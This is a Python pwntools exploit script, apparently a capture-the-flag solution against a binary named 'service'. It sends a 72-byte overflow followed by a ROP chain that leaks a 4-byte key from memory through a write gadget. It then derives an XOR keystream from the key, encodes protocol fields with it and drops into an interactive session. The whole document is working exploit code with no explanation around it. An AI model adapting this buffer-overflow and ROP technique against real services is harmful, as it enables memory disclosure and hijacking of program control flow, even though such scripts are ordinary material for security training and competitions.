#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./service', checksec=False)

POP_RDI = 0x401529
POP_RSI = 0x401dd5
RET = 0x40101a
STRLEN = 0x4011b0
MOV_RDX_RAX_JMP_WRITE = 0x401c32
STR4 = 0x4030ba
KEY_ADDR = 0x405060
OFFSET = 72


def start():
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    return process([elf.path])


p = start()

chain = flat(
    POP_RDI, STR4,
    STRLEN,
    POP_RDI, 1,
    POP_RSI, KEY_ADDR,
    MOV_RDX_RAX_JMP_WRITE,
    RET,
)

payload = b'A' * OFFSET + chain
assert len(payload) <= 255, 'payload exceeds SUBMIT limit'

p.sendlineafter(b'sh> ', b'SUBMIT 255')
p.recvuntil(b'GO\n')
p.send(payload.ljust(255, b'\x00'))

p.recvn(3)
raw = p.recvn(4, timeout=3)
key = u32(raw)
stream = p32(key, endian='big')

log.success('key u32   : %#010x', key)
log.success('keystream : %s', stream.hex())

header = xor(bytes([3, 0x00, 0x04, 0x00]), stream)
body = xor(p32(0xfffffffc), stream)
log.info('header enc: %s', header.hex())
log.info('body   enc: %s', body.hex())

p.interactive()
